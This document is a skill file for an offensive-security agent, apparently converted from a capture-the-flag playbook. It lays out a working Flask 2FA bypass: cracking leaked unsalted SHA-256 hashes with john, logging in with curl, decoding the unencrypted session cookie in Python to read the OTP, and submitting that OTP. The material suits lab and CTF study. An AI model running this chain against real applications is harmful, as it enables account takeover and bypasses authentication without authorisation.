---
id: flask-client-side-session-otp-disclosure-read-the-2fa-code-from-the-signed-cookie
name: Flask client-side session OTP disclosure — read the 2FA code from the signed cookie
description: Flask's default session is a client-side cookie: the data is base64url-encoded and usually zlib-compressed, then signed with SECRET_KEY. Signing provides integrity, not confidentiality. If an application stores a second-factor secret or OTP in session, any user who can obtain the cookie (for example after logging in with a cracked password) can decode the payload and read the OTP without knowing SECRET_KEY. This chain combines a leaked unsalted SHA-256 password database with the cookie disclosure to bypass admin 2FA.
category: web
triggers: [flask login 2fa flow with session-stored otp, leaked password hashes available offline, session cookie payload visible in set-cookie, no server-side session store or encrypted cookie, flask, client-side, session, otp, disclosure, read]
tools: [python3, requests, curl, sqlite3, john, hashcat, flask-unsign]
artifacts: [.db, .txt]
requires: [target]
auto: false
trusted: false
priority: 50
network: true
validation: tested
source_playbook: web-flask-session-otp-2fa-bypass
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: tested
---
# Flask client-side session OTP disclosure — read the 2FA code from the signed cookie

> Converted from a technique playbook. **Draft:** review the commands and
> replace challenge-specific values before setting `auto: true` and
> `trusted: true`.

**Source:** `web-flask-session-otp-2fa-bypass.json` (`TECH-9B4C7000700CF154`)
**Source validation:** `tested`

## When to use

- Flask login/2FA flow with session-stored OTP
- Leaked password hashes available offline
- Session cookie payload visible in Set-Cookie
- No server-side session store or encrypted cookie

## Steps

### 1. Find where the OTP is stored

Read the Flask source. Look for session assignments around login and 2FA. If the OTP or its secret is placed in session before the 2FA redirect, the value is client-side. Note the OTP lifetime and the exact form field name.

```bash
grep -nE "session\[|two_fa|otp|2fa" app.py
```

**Expected:** session['otp_secret'] = ... and a /two_fa handler that compares the submitted OTP to that session value.

### 2. Crack the leaked unsalted SHA-256 hashes

Dump the leaked users table and identify the admin hash. Unsalted SHA-256 is fast to test with rockyou. Use john or hashcat, then try the recovered password on the live login.

```bash
sqlite3 users.db 'SELECT username,password,two_fa FROM users;'; john --format=raw-sha256 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt; john --show --format=raw-sha256 hashes.txt
```

**Expected:** The admin password is recovered from rockyou or a small rule set.

### 3. Log in and capture the 2FA session cookie

POST the admin credentials to /login and keep the cookie jar. A successful password check with two_fa enabled redirects to /two_fa and sets a session cookie containing the OTP metadata. Do not follow the redirect with a POST body; capture the cookie first.

```bash
curl -sS -c jar -b jar -X POST 'http://TARGET/login' --data 'username=admin&password=...' -D headers.txt -o /dev/null; grep -i '^set-cookie' headers.txt
```

**Expected:** HTTP 302 to /two_fa and a session cookie beginning with '.eJ' (compressed Flask session).

### 4. Decode the cookie payload without SECRET_KEY

Split the cookie on '.', take the payload segment (the second segment when the cookie starts with a dot), base64url-decode it, and zlib-decompress if needed. The result is JSON; read the OTP field. The signature is irrelevant for reading.

```python
import base64, zlib, json, re
cookie = open('jar').read()
value = re.search(r'session\s+(\S+)', cookie).group(1)
parts = value.split('.')
segment = parts[1] if len(parts) > 3 else parts[0].lstrip('.')
raw = base64.urlsafe_b64decode(segment + '=' * (-len(segment) % 4))
try:
    payload = zlib.decompress(raw)
except zlib.error:
    payload = raw
session = json.loads(payload)
print(session)
otp = session.get('otp_secret') or session.get('otp')
print('OTP:', otp)
```

**Expected:** JSON such as {'logged':'false','otp_secret':'1234','username':'admin'} and the 4-digit OTP.

### 5. Submit the disclosed OTP and read the flag

POST the OTP to the 2FA endpoint with the same cookie jar, follow the redirect, then GET the protected page. Keep the request within the OTP lifetime (often 120 seconds).

```bash
curl -sS -c jar -b jar -L 'http://TARGET/two_fa' --data 'otp=OTP' -o home.html; grep -oE '[A-Za-z0-9_]+\{[^}]+\}' home.html
```

**Expected:** The 2FA check succeeds, the session gains logged=true, and the protected page renders the flag.

## Placeholders to review

`SELECT`, `FROM`, `POST`, `TARGET`, `OTP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
